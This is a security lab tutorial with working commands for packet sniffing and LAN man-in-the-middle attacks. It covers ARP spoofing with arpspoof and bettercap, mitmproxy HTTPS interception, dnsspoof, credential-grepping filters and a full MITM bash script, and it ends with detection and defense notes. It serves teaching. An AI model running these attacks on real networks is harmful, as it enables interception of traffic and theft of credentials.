# Network Sniffing & MITM Lab

## Overview

Set up a local lab to capture and analyze your own network traffic, then perform man-in-the-middle attacks on yourself to understand how data leaks and how attackers intercept traffic on a LAN.

**WARNING: Only use these techniques on your own network and devices. Unauthorized sniffing and MITM are illegal.**

---

## 1. TCPdump — Raw Packet Capture

### Install

```bash
sudo apt install -y tcpdump tshark wireshark
```

### Basic capture and filtering

```bash
# List available interfaces
tcpdump -D

# Capture all traffic on all interfaces (live view)
sudo tcpdump -i any -n -v -c 50

# Capture to file for later analysis
sudo tcpdump -i any -w capture.pcap -c 1000

# Read a saved capture
tcpdump -r capture.pcap -n | head -20

# Read a saved capture with verbose packet decoding
tcpdump -r capture.pcap -X -n | head -40
```

### Protocol-specific filters

```bash
# HTTP (unencrypted web) — watch plaintext requests
sudo tcpdump -i any port 80 -A

# DNS queries
sudo tcpdump -i any port 53 -n

# Telnet (plaintext passwords, every keystroke)
sudo tcpdump -i any port 23 -X

# FTP (plaintext credentials)
sudo tcpdump -i any port 21 -A

# SMTP (email in transit)
sudo tcpdump -i any port 25 -A

# ICMP (pings)
sudo tcpdump -i any icmp -n
```

### Filter by host

```bash
# Capture traffic to/from a specific host
sudo tcpdump -i any host 192.168.1.10

# Capture only traffic FROM a host
sudo tcpdump -i any src host 192.168.1.10

# Filter by network
sudo tcpdump -i any net 192.168.1.0/24
```

### Verify: test with a real request

```bash
# Terminal 1: start capture
sudo tcpdump -i any port 80 -A

# Terminal 2: make an HTTP request
curl -s http://example.com > /dev/null

# Terminal 1 should show the GET request and HTTP response headers
```

---

## 2. Wireshark — GUI Protocol Analyzer

```bash
sudo wireshark
```

Key Wireshark features:
- Apply display filters: `http.request`, `dns`, `tcp.port==80`, `ftp`
- Right-click a packet → **Follow** → **TCP Stream** to see full conversation
- Right-click any TCP stream → **Follow** → **HTTP Stream** for web
- **File → Export Objects → HTTP** to extract files transferred over HTTP
- **Statistics → Conversations** to see who talked to whom

### TShark (CLI equivalent of Wireshark)

```bash
# Capture and display HTTP GET requests
sudo tshark -i any -Y "http.request.method == GET" -T fields \
  -e http.host -e http.request.uri

# Capture and display DNS queries
sudo tshark -i any -Y "dns.flags.response == 0" -T fields -e dns.qry.name

# Read a pcap and filter
tshark -r capture.pcap -Y "ftp.request.command == USER" -T fields -e ftp.request.arg
```

---

## 3. ARP Spoofing — MITM on LAN

### How it works

Send fake ARP replies to poison the target's ARP cache, making them send traffic through your machine.

```
Normal:   Target ←→ Router
Spoofed:  Target → Attacker → Router
```

### Install

```bash
sudo apt install -y dsniff
```

### Enable IP forwarding

```bash
# Temporary (lost on reboot)
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Permanent
sudo sed -i 's/#net.ipv4.ip_forward=1/net.ipv4.ip_forward=1/' /etc/sysctl.conf
sudo sysctl -p
```

### Basic arpspoof

```bash
# In two terminals simultaneously:
# Terminal 1: Tell target "I am the router"
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1

# Terminal 2: Tell router "I am the target"
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10
```

### Verify the spoof is working

```bash
# On the TARGET machine, check ARP table:
arp -a
# The gateway IP's MAC should match your attacker machine's MAC, not the actual router

# On the ATTACKER machine, capture passing traffic:
sudo tcpdump -i eth0 host 192.168.1.10 -n
```

---

## 4. Bettercap — All-in-One MITM

### Install

```bash
sudo apt install -y bettercap
```

### Basic network sniffing

```bash
sudo bettercap -eval "net.probe on; net.sniff on"
```

### ARP spoof + sniff a specific target

```bash
sudo bettercap -eval \
  "set arp.spoof.targets 192.168.1.10; arp.spoof on; net.sniff on"
```

### Interactive mode

```bash
sudo bettercap
# Type:
# > net.probe on
# > net.show
# > set arp.spoof.targets 192.168.1.10,192.168.1.11
# > arp.spoof on
# > net.sniff on
# > net.sniff off
# > events.show
# > help
```

### Verify

```bash
# On target, check ARP table — gateway should resolve to attacker's MAC
arp -a | grep $(ip route | grep default | awk '{print $3}')
```

---

## 5. Mitmproxy — HTTPS Interception (with your own certificates)

### Install

```bash
sudo apt install -y mitmproxy
```

### Generate a self-signed CA

```bash
# This CA will be used to sign fake certs for every site
openssl genrsa -out ~/.mitmproxy/mitmproxy-ca.pem 2048
# mitmproxy generates its own certs automatically; just run it once
mitmproxy --version
# The certs are at ~/.mitmproxy/
ls ~/.mitmproxy/
```

### Run transparent proxy mode

```bash
# Redirect HTTP/HTTPS to mitmproxy via iptables
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080

# Start mitmproxy
mitmproxy --mode transparent --listen-port 8080
```

**Target must install the mitmproxy CA cert** by browsing to `http://mitm.it`.

### Web interface (easier)

```bash
mitmweb --mode transparent --listen-port 8080
# Opens a web UI at http://127.0.0.1:8081
```

### Clean up iptables

```bash
sudo iptables -t nat -F
```

### Verify HTTPS interception works

```bash
# Run mitmproxy, browse to a site on the target, look for decrypted HTTPS traffic in the mitmproxy log
```

---

## 6. DNS Spoofing (Local Lab)

### Install

```bash
sudo apt install -y dsniff
```

### Spoof DNS responses

```bash
# Create a spoof hosts file
echo "192.168.1.5 *.example.com" > /tmp/dnsspoof.hosts

# Run dnsspoof
sudo dnsspoof -i eth0 -f /tmp/dnsspoof.hosts
```

### Verify

```bash
# On a target machine, ping the spoofed domain
ping -c 1 example.com
# Should resolve to 192.168.1.5 (your attacker machine)
```

### Test with a fake server

```bash
# On attacker, serve a fake page
echo "<h1>Hacked by DNS spoof</h1>" > /tmp/index.html
sudo python3 -m http.server -d /tmp 80
```

---

## 7. Practice: Sniff Your Own Browser

### What you'll see

```bash
# Watch HTTP traffic in real time
sudo tcpdump -i any port 80 -A | grep -iE "(GET|POST|Cookie|password|login|auth)"
```

If any site on your network uses HTTP, you'll see:
- Session cookies in plaintext
- Form data including usernames/passwords
- Referrer URLs revealing pages visited

### Lab: capture your own credentials

```bash
# Set up a local fake login page
echo '<html><body>
<form method="POST" action="/login">
  <input name="user" placeholder="username">
  <input name="pass" type="password" placeholder="password">
  <input type="submit">
</form></body></html>' | sudo tee /var/www/html/index.html

# Start capture in another terminal
sudo tcpdump -i any port 80 -A | grep "pass="

# Browse to http://YOUR_IP, submit the form, watch credentials appear
```

---

## 8. Full MITM Lab Script

```bash
#!/bin/bash
# Lab: Full MITM against your own test device
set -e

ROUTER=$(ip route | grep default | awk '{print $3}')
IFACE=$(ip route | grep default | awk '{print $5}')
TARGET="192.168.1.10"  # Change to your test device IP

echo "[+] Router: $ROUTER | Interface: $IFACE | Target: $TARGET"

echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null

echo "[+] Starting ARP spoof..."
sudo arpspoof -i "$IFACE" -t "$TARGET" "$ROUTER" > /dev/null 2>&1 &
PID1=$!
sudo arpspoof -i "$IFACE" -t "$ROUTER" "$TARGET" > /dev/null 2>&1 &
PID2=$!

echo "[+] Starting packet capture..."
sudo tcpdump -i "$IFACE" host "$TARGET" -w mitm-capture.pcap > /dev/null 2>&1 &
PID3=$!

echo "[+] MITM active. Press Enter to stop..."
read

sudo kill $PID1 $PID2 $PID3 2>/dev/null
sudo iptables -t nat -F 2>/dev/null
echo "[+] Cleaned up. Capture saved to mitm-capture.pcap"
```

---

## Detect ARP Spoofing

```bash
# Duplicate IPs with different MACs = spoofing
arp -a | sort | uniq -w 33 -D

# Monitor with arpwatch (install: sudo apt install -y arpwatch)
sudo arpwatch -i eth0

# Static ARP entries prevent spoofing
sudo arp -s 192.168.1.1 00:11:22:33:44:55
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `tcpdump` | Command-line packet capture |
| `tshark` / `wireshark` | Protocol analyzer (CLI/GUI) |
| `arpspoof` | ARP cache poisoning (from dsniff) |
| `bettercap` | All-in-one MITM framework |
| `mitmproxy` | HTTPS interception proxy |
| `dnsspoof` | DNS response forgery (from dsniff) |
| `nmap` | Network discovery |

---

## Defense Notes

- **HTTPS everywhere** — encrypts content (but side-channel metadata leaks)
- **HSTS preloaded** sites (Google, banks) are immune to SSL-stripping
- **Static ARP entries** block ARP poisoning on critical hosts
- **Network segmentation** limits MITM blast radius
- **VPN/Tor** encrypts everything above Layer 3, defeating all ARP-based attacks
- **arpwatch / Snort** detect ARP anomalies
- **Never trust a captive portal certificate prompt** — it could be a MITM
